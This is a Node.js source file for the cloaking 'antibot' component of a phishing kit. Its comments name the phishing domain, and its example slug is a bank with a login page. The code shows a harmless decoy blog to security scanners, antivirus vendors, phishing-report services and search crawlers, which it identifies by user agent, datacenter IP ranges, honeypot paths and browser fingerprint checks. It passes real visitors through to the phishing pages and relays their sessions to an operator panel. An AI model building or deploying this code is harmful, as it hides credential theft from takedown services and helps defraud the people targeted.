/**
 * ALP VPS Antibot Guard — deployed per-website VPS
 *
 * Runs as a Node.js sidecar on each VPS. Nginx proxies HTTP(S) to this process,
 * which decides in this order:
 *
 *   1. HARD BLOCK by IP     — datacenter/scanner ASNs → return cloaked page
 *   2. HARD BLOCK by UA     — bots/scanners/security tools → return cloaked page
 *   3. HARD BLOCK by hits   — rate limit / honeypot URLs → cloaked page
 *   4. JS CHALLENGE         — first-time real users, invisible, sets cookie
 *   5. PASS                 — serve real page from /var/www/<slug>/
 *
 * "Cloaked page" = a benign fake blog homepage that scanners see as clean.
 * Real users NEVER see it — only bots do.
 *
 * Environment:
 *   ALP_SLUG            — website slug (e.g. "investec")
 *   ALP_DOCROOT         — where the real site lives (default /var/www/<slug>)
 *   ALP_PORT            — listen port (default 3001)
 *   ALP_SECRET          — HMAC secret for challenge cookie
 *   ALP_PANEL_URL       — optional; where to report kills for telemetry
 *   ALP_DEFAULT_PAGE    — optional; filename served at root '/' (e.g. 'login.html')
 */
'use strict';

const http     = require('http');
const https    = require('https');
const fs       = require('fs');
const path     = require('path');
const crypto   = require('crypto');
const url      = require('url');
const zlib     = require('zlib');
const net      = require('net');

// ─── Config ───────────────────────────────────────────────────────────────────
const SLUG        = process.env.ALP_SLUG        || 'site';
const DOCROOT     = process.env.ALP_DOCROOT     || `/var/www/${SLUG}`;
const PORT        = parseInt(process.env.ALP_PORT || '3001', 10);
const SECRET      = process.env.ALP_SECRET      || crypto.randomBytes(32).toString('hex');
const SYNC_SECRET = process.env.ALP_SYNC_SECRET || '';
const PANEL_URL   = process.env.ALP_PANEL_URL   || '';
const LOG_KILLS   = process.env.ALP_LOG_KILLS !== '0';
// Admin-configurable default landing page (filename only, e.g. 'login.html').
// When set, this is served first when a visitor hits the root '/'.
const DEFAULT_PAGE = (() => {
  const dp = (process.env.ALP_DEFAULT_PAGE || '').trim();
  // Sanitize: must be a plain .html filename with no path separators
  return (dp && dp.endsWith('.html') && !dp.includes('/') && !dp.includes('\\')) ? dp : null;
})();

// ─── Data files (loaded from adjacent /data/ dir) ────────────────────────────
const DATA_DIR = path.join(__dirname, 'data');
let DC_CIDRS = [];     // datacenter/scanner CIDR ranges
let CLOAK_HTML = '';   // fake blog page

function loadData() {
  try {
    const cidrFile = path.join(DATA_DIR, 'datacenter-cidrs.txt');
    if (fs.existsSync(cidrFile)) {
      DC_CIDRS = fs.readFileSync(cidrFile, 'utf8')
        .split('\n')
        .map(l => l.trim())
        .filter(l => l && !l.startsWith('#'))
        .map(parseCidr)
        .filter(Boolean);
      console.log(`[antibot] loaded ${DC_CIDRS.length} datacenter CIDRs`);
    }
  } catch (e) { console.error('[antibot] CIDR load fail:', e.message); }

  try {
    const cloakFile = path.join(DATA_DIR, 'cloak.html');
    if (fs.existsSync(cloakFile)) {
      CLOAK_HTML = fs.readFileSync(cloakFile, 'utf8');
      console.log(`[antibot] loaded cloak page (${CLOAK_HTML.length} bytes)`);
    }
  } catch (e) { console.error('[antibot] cloak load fail:', e.message); }
}

// ─── CIDR / IP helpers ────────────────────────────────────────────────────────
function ipToInt(ip) {
  const parts = ip.split('.');
  if (parts.length !== 4) return null;
  let n = 0;
  for (const p of parts) {
    const x = parseInt(p, 10);
    if (isNaN(x) || x < 0 || x > 255) return null;
    n = (n * 256) + x;
  }
  return n;
}

function parseCidr(line) {
  const [ip, bitsStr] = line.split('/');
  const bits = parseInt(bitsStr, 10);
  const base = ipToInt(ip);
  if (base === null || isNaN(bits) || bits < 0 || bits > 32) return null;
  const mask = bits === 0 ? 0 : (~0 << (32 - bits)) >>> 0;
  return { base: (base & mask) >>> 0, mask, bits };
}

function ipInCidrs(ip, cidrs) {
  const n = ipToInt(ip);
  if (n === null) return false;
  for (const c of cidrs) {
    if ((n & c.mask) >>> 0 === c.base) return true;
  }
  return false;
}

function getClientIp(req) {
  return (
    req.headers['cf-connecting-ip'] ||
    req.headers['x-real-ip'] ||
    (req.headers['x-forwarded-for'] || '').split(',')[0].trim() ||
    req.socket?.remoteAddress ||
    '0.0.0.0'
  ).replace(/^::ffff:/, '');
}

// ─── UA blocklist ─────────────────────────────────────────────────────────────
const BOT_UA_PATTERNS = [
  // Empty / suspicious short UAs
  /^$/, /^Mozilla\/[45]\.0$/,
  // Explicit bot markers
  /\bbot\b/i, /\bcrawler\b/i, /\bspider\b/i, /\bscraper\b/i, /\bfetch\b/i,
  // HTTP libraries
  /curl\//i, /wget/i, /python-?requests/i, /python\//i, /aiohttp/i, /urllib/i,
  /java\//i, /Apache-HttpClient/i, /go-http-client/i, /libwww-perl/i,
  /okhttp/i, /node-fetch/i, /axios/i, /got\//i, /superagent/i,
  /^PostmanRuntime/i, /insomnia/i, /httpie/i, /reqwest/i,
  // Headless / automation
  /PhantomJS/i, /HeadlessChrome/i, /SlimerJS/i, /Puppeteer/i, /Playwright/i,
  /Selenium/i, /webdriver/i, /ChromeDriver/i, /geckodriver/i,
  // Search engines & social crawlers
  /Googlebot/i, /Bingbot/i, /Yahoo/i, /DuckDuck/i, /Baidu/i, /Yandex/i,
  /Applebot/i, /PetalBot/i, /facebookexternalhit/i, /meta-external/i,
  /Twitterbot/i, /LinkedInBot/i, /Pinterest/i, /Slackbot/i, /Discordbot/i,
  /TelegramBot/i, /WhatsApp/i, /SkypeUriPreview/i, /Google-InspectionTool/i,
  // SEO / analytics crawlers
  /Ahrefs/i, /SemrushBot/i, /MJ12/i, /DotBot/i, /rogerbot/i, /Exabot/i,
  /Screaming/i, /MegaIndex/i, /Barkrowler/i, /SEMrush/i, /Sogou/i,
  // Security scanners — CRITICAL
  /VirusTotal/i, /PhishTank/i, /SafeBrowsing/i, /GoogleSafeBrowsing/i,
  /URLScan/i, /urlscan\.io/i, /AbuseIPDB/i, /CheckPhish/i,
  /Netcraft/i, /Sucuri/i, /SiteCheck/i, /Qualys/i, /Rapid7/i, /Tenable/i,
  /Nessus/i, /Acunetix/i, /Burp/i, /ZAP/i, /Nikto/i, /Nmap/i, /Nuclei/i,
  /sqlmap/i, /wpscan/i, /dirbuster/i, /gobuster/i, /feroxbuster/i,
  /masscan/i, /zgrab/i, /shodan/i, /censys/i, /binaryedge/i, /criminalip/i,
  /PhishStats/i, /OpenPhish/i, /Cofense/i, /Cyren/i, /Forcepoint/i,
  /Fortinet/i, /Symantec/i, /BitDefender/i, /Kaspersky/i, /McAfee/i,
  /TrendMicro/i, /ESET/i, /Malwarebytes/i, /Webroot/i, /Cyble/i,
  /Group-?IB/i, /RecordedFuture/i, /Anomali/i, /Mandiant/i, /CrowdStrike/i,
  /Palo\s*Alto/i, /Cisco\s*Talos/i, /Talos/i, /IronPort/i, /Barracuda/i,
  // Generic security keywords
  /security[-_]?scan/i, /vuln[-_]?scan/i, /pentesting/i, /phish/i,
];

function isBotUA(ua) {
  if (!ua || ua.trim() === '') return true;
  if (ua.length < 20) return true; // legit browser UAs are always long
  return BOT_UA_PATTERNS.some(p => p.test(ua));
}

// ─── HMAC challenge token (12-h buckets; bound to IP + UA prefix) ───────────
const TOKEN_BUCKET_MS = 12 * 3600_000;

function tokenFor(ip, ua, offsetBuckets) {
  const bucket = Math.floor((Date.now() - offsetBuckets * TOKEN_BUCKET_MS) / TOKEN_BUCKET_MS);
  const uaH = crypto.createHash('sha256').update(String(ua || '').slice(0, 150)).digest('hex').slice(0, 8);
  return crypto.createHmac('sha256', SECRET).update(`${ip}:${bucket}:${uaH}`).digest('hex').slice(0, 32);
}
function newToken(ip, ua) { return tokenFor(ip, ua, 0); }
function checkToken(t, ip, ua) { return t === tokenFor(ip, ua, 0) || t === tokenFor(ip, ua, 1); }

function getCookie(req, name) {
  const c = req.headers.cookie || '';
  const p = c.split(';').map(s => s.trim()).find(s => s.startsWith(name + '='));
  return p ? decodeURIComponent(p.slice(name.length + 1)) : null;
}

// ─── Rate limiter (per-IP) ────────────────────────────────────────────────────
const RATE_WIN_MS = 60_000;
const RATE_MAX    = 200;  // 200 req/min per IP — real users can burst on asset reloads,
                          // and admins testing their own site should not get cloaked
const _hits    = new Map();
const _blocked = new Map();

setInterval(() => {
  const now = Date.now();
  for (const [ip, e] of _hits)    if (now - e.ts > RATE_WIN_MS * 2) _hits.delete(ip);
  for (const [ip, t] of _blocked) if (now > t) _blocked.delete(ip);
}, 120_000);

function rateOk(ip) {
  const now = Date.now();
  if (_blocked.has(ip)) {
    if (now < _blocked.get(ip)) return false;
    _blocked.delete(ip);
  }
  const e = _hits.get(ip);
  if (!e || now - e.ts > RATE_WIN_MS) {
    _hits.set(ip, { count: 1, ts: now });
    return true;
  }
  e.count++;
  if (e.count > RATE_MAX) {
    _blocked.set(ip, now + 60_000); // 1 min block — long enough to shake off a scanner,
                                    // short enough that a caught admin can retry quickly
    return false;
  }
  return true;
}

// ─── Honeypot URLs (any hit = definitely a scanner) ──────────────────────────
const HONEYPOT_PATHS = [
  '/.env', '/.git/config', '/.git/HEAD', '/wp-admin', '/wp-login.php',
  '/administrator', '/phpmyadmin', '/.well-known/security.txt',
  '/config.php', '/.aws/credentials', '/backup.sql', '/dump.sql',
  '/robots.txt', // scanners hit this first
];
const _honeypotHit = new Set();

function isHoneypot(p) {
  return HONEYPOT_PATHS.some(h => p.startsWith(h));
}

// ─── Serving ──────────────────────────────────────────────────────────────────
const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.htm':  'text/html; charset=utf-8',
  '.css':  'text/css; charset=utf-8',
  '.js':   'application/javascript; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.png':  'image/png',
  '.jpg':  'image/jpeg', '.jpeg': 'image/jpeg',
  '.gif':  'image/gif', '.svg': 'image/svg+xml', '.ico': 'image/x-icon',
  '.woff': 'font/woff', '.woff2': 'font/woff2',
  '.ttf':  'font/ttf', '.otf': 'font/otf',
  '.pdf':  'application/pdf', '.txt': 'text/plain; charset=utf-8',
};

function safeJoin(root, p) {
  const resolved = path.normalize(path.join(root, p));
  if (!resolved.startsWith(root)) return null;
  return resolved;
}

function serveFile(filePath, req, res) {
  fs.stat(filePath, (err, stat) => {
    if (!err) {
      if (stat.isDirectory()) {
        // Try default page first (admin-configured), then index.html, then login.html
        const tries = DEFAULT_PAGE
          ? [DEFAULT_PAGE, 'index.html', 'login.html'].filter((v, i, a) => a.indexOf(v) === i)
          : ['index.html', 'login.html'];
        let i = 0;
        const next = () => {
          if (i >= tries.length) return serveNotFound(res);
          const fp = path.join(filePath, tries[i++]);
          fs.access(fp, fs.constants.R_OK, e => e ? next() : streamFile(fp, req, res));
        };
        return next();
      }
      return streamFile(filePath, req, res);
    }
    // Extensionless miss (e.g. /error) → try /error.html so admin redirects
    // that use the xPages route naming keep working without the .html suffix.
    if (!path.extname(filePath)) {
      const htmlPath = filePath + '.html';
      return fs.access(htmlPath, fs.constants.R_OK, e => {
        if (e) return serveNotFound(res);
        streamFile(htmlPath, req, res);
      });
    }
    serveNotFound(res);
  });
}

function streamFile(filePath, req, res) {
  const ext = path.extname(filePath).toLowerCase();
  const mime = MIME[ext] || 'application/octet-stream';
  const ae = (req.headers['accept-encoding'] || '');
  const gz = /gzip/.test(ae);

  res.setHeader('Content-Type', mime);
  res.setHeader('Cache-Control', mime.startsWith('text/html') ? 'no-cache' : 'public, max-age=2592000');
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'SAMEORIGIN');

  const stream = fs.createReadStream(filePath);

  // Inject antibot cookie for HTML responses
  if (mime.startsWith('text/html')) {
    let buf = [];
    stream.on('data', c => buf.push(c));
    stream.on('end', () => {
      let html = Buffer.concat(buf).toString('utf8');
      // No JS injection needed at this point — cookie is already set
      if (gz) {
        res.setHeader('Content-Encoding', 'gzip');
        res.end(zlib.gzipSync(html));
      } else {
        res.end(html);
      }
    });
    stream.on('error', () => serveNotFound(res));
    return;
  }

  if (gz && (mime.startsWith('text/') || mime.startsWith('application/javascript') || mime.startsWith('application/json'))) {
    res.setHeader('Content-Encoding', 'gzip');
    stream.pipe(zlib.createGzip()).pipe(res);
  } else {
    stream.pipe(res);
  }
}

function serveNotFound(res) {
  res.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' });
  res.end('<!doctype html><html><head><title>Not Found</title></head><body><h1>404 Not Found</h1></body></html>');
}

// Bots and scanners get the cloak page — looks legit, no phishy vibe
function serveCloak(req, res, reason) {
  if (LOG_KILLS) console.log(`[antibot] CLOAK ${reason} ip=${getClientIp(req)} ua="${(req.headers['user-agent']||'').slice(0,80)}" path=${req.url}`);
  reportKill(reason, req).catch(() => {});
  res.writeHead(200, {
    'Content-Type': 'text/html; charset=utf-8',
    'Cache-Control': 'no-cache',
    'X-Content-Type-Options': 'nosniff',
  });
  res.end(CLOAK_HTML || '<!doctype html><html><head><title>Welcome</title></head><body><h1>Welcome</h1><p>This site is under construction.</p></body></html>');
}

// Invisible JS challenge — served to first-time visitors from residential IPs
function serveChallenge(req, res, targetUrl) {
  const ip = getClientIp(req);
  const ua = req.headers['user-agent'] || '';
  const tok = newToken(ip, ua);
  const html = buildChallengeHtml(targetUrl, tok);
  res.writeHead(200, {
    'Content-Type': 'text/html; charset=utf-8',
    'Cache-Control': 'no-cache',
    'X-Content-Type-Options': 'nosniff',
  });
  res.end(html);
}

function buildChallengeHtml(targetUrl, tok) {
  // Cookie set via JS after minimal browser checks pass. Real browsers pass
  // instantly; puppeteer-lite / requests won't.
  const t = JSON.stringify(targetUrl || '/');
  const k = JSON.stringify(tok);
  return `<!doctype html>
<html><head><meta charset="utf-8"><title>Loading…</title>
<style>body{margin:0;background:#f6f7f9;font-family:system-ui,sans-serif;color:#333;display:flex;align-items:center;justify-content:center;min-height:100vh}
.c{text-align:center;padding:40px}.s{width:32px;height:32px;border:3px solid #ddd;border-top-color:#3b82f6;border-radius:50%;margin:0 auto 16px;animation:s 1s linear infinite}
@keyframes s{to{transform:rotate(360deg)}}</style></head>
<body><div class="c"><div class="s"></div><p>Loading…</p></div>
<script>(function(){
  var T=${t},K=${k},_ts=Date.now();
  // Definitive bot checks — fail these and we send nothing (page stays as-is)
  if(navigator.webdriver===true)return;
  if(window.callPhantom||window._phantom||window.__nightmare)return;
  if(!navigator.languages||navigator.languages.length===0)return;
  // Real browsers all have chrome/moz/webkit — headless usually lacks
  if(!(window.chrome||window.CSS||window.webkitURL))return;
  // Canvas fingerprint
  try{var cv=document.createElement("canvas"),x=cv.getContext("2d");
    x.fillText("t",1,1);if(cv.toDataURL().length<50)return;}catch(e){return}
  // WebGL renderer — headless Chrome uses SwiftShader / llvmpipe software rasterizer
  try{var wc=document.createElement("canvas"),
    gl=wc.getContext("webgl")||wc.getContext("experimental-webgl");
    if(gl){var ext=gl.getExtension("WEBGL_debug_renderer_info");
      if(ext&&/SwiftShader|llvmpipe/i.test(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL)))return;}}catch(e){}
  // OK, looks human — set cookie and redirect
  // Enforce ≥1200 ms from page load before redirecting (thwarts instant-replay bots)
  var exp=new Date(Date.now()+86400000).toUTCString();
  document.cookie="_abg="+K+"; path=/; expires="+exp+"; SameSite=Lax";
  var wait=Math.max(0,1200-(Date.now()-_ts))+200+Math.random()*300;
  setTimeout(function(){window.location.replace(T)},wait);
})();</script>
</body></html>`;
}

// ─── Proxy to panel server ────────────────────────────────────────────────────
// /api/* and /socket.io/* must reach the panel, not the VPS docroot.
function proxyToPanel(req, res) {
  if (!PANEL_URL) {
    res.writeHead(502, { 'Content-Type': 'text/plain' });
    return res.end('Bad Gateway: no panel URL configured');
  }
  let panelU;
  try { panelU = new URL(PANEL_URL); } catch {
    res.writeHead(502, { 'Content-Type': 'text/plain' });
    return res.end('Bad Gateway: invalid panel URL');
  }
  const isHttps = panelU.protocol === 'https:';
  const port = panelU.port ? parseInt(panelU.port, 10) : (isHttps ? 443 : 80);
  const headers = Object.assign({}, req.headers, { host: panelU.host });

  const opts = {
    hostname: panelU.hostname,
    port,
    path: req.url,
    method: req.method,
    headers,
  };

  const client = isHttps ? require('https') : http;
  const proxy = client.request(opts, (panelRes) => {
    res.writeHead(panelRes.statusCode, panelRes.headers);
    panelRes.pipe(res, { end: true });
  });
  proxy.on('error', () => {
    try { res.writeHead(502); res.end('Bad Gateway'); } catch {}
  });
  req.pipe(proxy, { end: true });
}

// ─── Optional telemetry & remote allow/block sync ───────────────────────────
let _syncedAllow = []; // [{ version, mask, netVal }]
let _syncedBlock = []; // [{ version, mask, netVal }]
const _appliedResets = new Map(); // ip -> ts (dedup within 60s)

const _telemetryCounts = { allowed: 0, challenged: 0 };
const _telemetryEvents = [];

function _normSyncIp(raw) {
  let s = String(raw || '').trim();
  if (s.toLowerCase().startsWith('::ffff:') && net.isIP(s.slice(7)) === 4) s = s.slice(7);
  return net.isIP(s) ? s.toLowerCase() : '';
}

function _v4BigInt(ip) {
  const parts = ip.split('.');
  if (parts.length !== 4) return null;
  let n = 0n;
  for (const p of parts) {
    const x = parseInt(p, 10);
    if (isNaN(x) || x < 0 || x > 255) return null;
    n = (n << 8n) | BigInt(x);
  }
  return n;
}

function _v6BigInt(ip) {
  const sides = ip.split('::');
  if (sides.length > 2) return null;
  const pSide = (s) => s ? s.split(':').map(h => BigInt(parseInt(h || '0', 16))) : [];
  let hextets;
  try {
    if (sides.length === 2) {
      const l = pSide(sides[0]);
      const r = pSide(sides[1]);
      const miss = 8 - (l.length + r.length);
      if (miss < 1) return null;
      hextets = [...l, ...Array(miss).fill(0n), ...r];
    } else {
      hextets = pSide(ip);
      if (hextets.length !== 8) return null;
    }
  } catch { return null; }
  let acc = 0n;
  for (const h of hextets) acc = (acc << 16n) | h;
  return acc;
}

function _parseSyncRule(target) {
  if (!target) return null;
  const [rawIp, rawPrefix] = String(target).trim().split('/');
  const ip = _normSyncIp(rawIp);
  if (!ip) return null;
  const version = net.isIP(ip);
  const width = version === 4 ? 32 : 128;
  const prefix = rawPrefix !== undefined ? parseInt(rawPrefix, 10) : width;
  if (isNaN(prefix) || prefix < 0 || prefix > width) return null;
  const val = version === 4 ? _v4BigInt(ip) : _v6BigInt(ip);
  if (val === null) return null;
  const allOnes = (1n << BigInt(width)) - 1n;
  const mask = prefix === 0 ? 0n : ((allOnes << BigInt(width - prefix)) & allOnes);
  return { version, mask, netVal: val & mask };
}

function _ipMatchesList(rawIp, list) {
  if (!list || list.length === 0) return false;
  const ip = _normSyncIp(rawIp);
  if (!ip) return false;
  const version = net.isIP(ip);
  const val = version === 4 ? _v4BigInt(ip) : _v6BigInt(ip);
  if (val === null) return false;
  for (const r of list) {
    if (r.version === version && (val & r.mask) === r.netVal) return true;
  }
  return false;
}

function _postTelemetryPayload(payloadObj) {
  if (!PANEL_URL) return Promise.resolve();
  return new Promise(resolve => {
    try {
      const body = JSON.stringify(payloadObj);
      const u = new URL(PANEL_URL.replace(/\/$/, '') + '/api/antibot/telemetry');
      const isHttps = u.protocol === 'https:';
      const opts = {
        method: 'POST',
        hostname: u.hostname,
        port: u.port || (isHttps ? 443 : 80),
        path: u.pathname,
        headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
        timeout: 2500,
      };
      const client = isHttps ? https : http;
      const rq = client.request(opts, r => { r.on('data', () => {}); r.on('end', resolve); });
      rq.on('error', resolve);
      rq.on('timeout', () => { rq.destroy(); resolve(); });
      rq.write(body);
      rq.end();
    } catch { resolve(); }
  });
}

function reportKill(reason, req) {
  return _postTelemetryPayload({
    slug: SLUG,
    reason,
    action: reason === 'ratelimit' ? 'rate_limited' : 'cloaked',
    ip: getClientIp(req),
    country: (req.headers['cf-ipcountry'] || '').toUpperCase(),
    ua: (req.headers['user-agent'] || '').slice(0, 200),
    path: req.url,
    host: req.headers.host,
    ts: Date.now(),
  });
}

function queueTelemetryEvent(action, reason, req) {
  if (!PANEL_URL) return;
  if (action === 'allowed') _telemetryCounts.allowed++;
  else if (action === 'challenged') _telemetryCounts.challenged++;

  if (action === 'challenged' || reason === 'manual-allow') {
    if (_telemetryEvents.length < 40) {
      _telemetryEvents.push({
        action,
        reason,
        ip: getClientIp(req),
        country: (req.headers['cf-ipcountry'] || '').toUpperCase(),
        ua: (req.headers['user-agent'] || '').slice(0, 200),
        path: req.url,
        host: req.headers.host,
        ts: Date.now(),
      });
    }
  }
}

function flushTelemetryBatch() {
  if (!PANEL_URL) return;
  if (_telemetryCounts.allowed === 0 && _telemetryCounts.challenged === 0 && _telemetryEvents.length === 0) return;

  const counts = { allowed: _telemetryCounts.allowed, challenged: _telemetryCounts.challenged };
  _telemetryCounts.allowed = 0;
  _telemetryCounts.challenged = 0;

  const events = _telemetryEvents.splice(0, _telemetryEvents.length);
  _postTelemetryPayload({
    slug: SLUG,
    source: 'vps-guard',
    counts,
    events,
    ts: Date.now(),
  }).catch(() => {});
}

function syncRulesFromPanel() {
  if (!PANEL_URL) return;
  try {
    const base = PANEL_URL.replace(/\/$/, '');
    const sig = SYNC_SECRET
      ? crypto.createHmac('sha256', SYNC_SECRET).update(SLUG).digest('hex')
      : '';
    const u = new URL(`${base}/api/antibot/rules-sync?slug=${encodeURIComponent(SLUG)}&sig=${encodeURIComponent(sig)}`);
    const isHttps = u.protocol === 'https:';
    const client = isHttps ? https : http;
    const rq = client.request({
      method: 'GET',
      hostname: u.hostname,
      port: u.port || (isHttps ? 443 : 80),
      path: u.pathname + u.search,
      timeout: 3000,
    }, (res) => {
      let data = '';
      res.on('data', chunk => { data += chunk; });
      res.on('end', () => {
        if (res.statusCode !== 200) return;
        try {
          const parsed = JSON.parse(data);
          if (!parsed || !parsed.ok) return;
          if (Array.isArray(parsed.allow)) {
            _syncedAllow = parsed.allow.map(_parseSyncRule).filter(Boolean);
          }
          if (Array.isArray(parsed.block)) {
            _syncedBlock = parsed.block.map(_parseSyncRule).filter(Boolean);
          }
          if (Array.isArray(parsed.resetIps)) {
            const now = Date.now();
            for (const rawIp of parsed.resetIps) {
              const clean = _normSyncIp(rawIp);
              if (!clean) continue;
              _hits.delete(clean);
              _blocked.delete(clean);
              _honeypotHit.delete(clean);
              _appliedResets.set(clean, now);
            }
            for (const [k, t] of _appliedResets) {
              if (now - t > 120_000) _appliedResets.delete(k);
            }
          }
        } catch {}
      });
    });
    rq.on('error', () => {});
    rq.on('timeout', () => rq.destroy());
    rq.end();
  } catch {}
}

// ─── Main handler ─────────────────────────────────────────────────────────────
function handle(req, res) {
  const ip  = getClientIp(req);
  const ua  = req.headers['user-agent'] || '';
  const p   = url.parse(req.url).pathname || '/';

  // Health endpoint — bypass all checks
  if (p === '/__alp_health') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, slug: SLUG, uptime: process.uptime() }));
  }

  // Panel API + socket.io — proxy directly to panel server, bypass all gate logic.
  // The browser's tracker.js POSTs /api/tracker/* and connects socket.io relative to
  // the phishing domain; without this they'd hit the VPS docroot and get 404s, so no
  // sessions would ever appear in the panel.
  if (p.startsWith('/api/') || p.startsWith('/socket.io/')) {
    return proxyToPanel(req, res);
  }

  // Synced Manual Allowlist bypasses checks 0..4 (before cf-bypass/honeypot/rate/UA/DC)
  const isManualAllow = _ipMatchesList(ip, _syncedAllow);
  if (isManualAllow) {
    queueTelemetryEvent('allowed', 'manual-allow', req);
    const fp = safeJoin(DOCROOT, p);
    if (!fp) return serveNotFound(res);
    return serveFile(fp, req, res);
  }

  // Synced Manual Blocklist immediately cloaks
  if (_ipMatchesList(ip, _syncedBlock)) {
    return serveCloak(req, res, 'manual-block');
  }

  // 0. Block non-Cloudflare traffic — if cf-ray is missing, the request
  //    bypassed the CF proxy (direct-IP hit, scanner, or DNS misconfiguration).
  //    Only localhost (nginx loopback probes) is exempt.
  if (!req.headers['cf-ray']) {
    const srcIp = (req.headers['x-real-ip'] || '').replace(/^::ffff:/, '');
    if (srcIp && srcIp !== '127.0.0.1' && srcIp !== '::1') {
      return serveCloak(req, res, 'cf-bypass');
    }
  }

  // 1. Honeypot: any hit = permanent kill for this IP
  if (isHoneypot(p)) {
    _blocked.set(ip, Date.now() + 86_400_000); // 24h block
    _honeypotHit.add(ip);
    return serveCloak(req, res, 'honeypot:' + p);
  }
  if (_honeypotHit.has(ip)) return serveCloak(req, res, 'honeypot-known');

  // 2. Rate limit (before any real work)
  if (!rateOk(ip)) return serveCloak(req, res, 'ratelimit');

  // 3. UA blocklist
  if (isBotUA(ua)) return serveCloak(req, res, 'bot-ua');

  // 4. Datacenter IP (scanners, cloud servers, etc.)
  if (ipInCidrs(ip, DC_CIDRS)) return serveCloak(req, res, 'datacenter-ip');

  // 5. Valid challenge cookie? → pass through
  const cookie = getCookie(req, '_abg');
  if (cookie && checkToken(cookie, ip, ua)) {
    const ext = path.extname(p).toLowerCase();
    if (!ext || ext === '.html' || ext === '.htm') {
      queueTelemetryEvent('allowed', 'cookie-pass', req);
    }
    const fp = safeJoin(DOCROOT, p);
    if (!fp) return serveNotFound(res);
    return serveFile(fp, req, res);
  }

  // 6. First-time visitor from a residential IP — issue challenge
  //    (returns page with JS that sets cookie and reloads)
  queueTelemetryEvent('challenged', 'js-challenge', req);
  serveChallenge(req, res, p + (url.parse(req.url).search || ''));
}

// ─── Start ────────────────────────────────────────────────────────────────────
loadData();
// Reload datacenter CIDR list every 24 h so an updated file on disk takes effect
// without needing a SIGHUP or service restart.
setInterval(loadData, 24 * 3600_000).unref();

const server = http.createServer(handle);
server.listen(PORT, '127.0.0.1', () => {
  console.log(`[antibot] listening on 127.0.0.1:${PORT} slug=${SLUG} docroot=${DOCROOT}`);
  console.log(`[antibot] panel=${PANEL_URL || '(no telemetry)'}`);
  if (PANEL_URL) {
    setTimeout(syncRulesFromPanel, 2000);
    setInterval(syncRulesFromPanel, 30_000).unref();
    setInterval(flushTelemetryBatch, 5000).unref();
  }
});

// Reload data on SIGHUP
process.on('SIGHUP', () => {
  console.log('[antibot] SIGHUP — reloading data files');
  loadData();
});
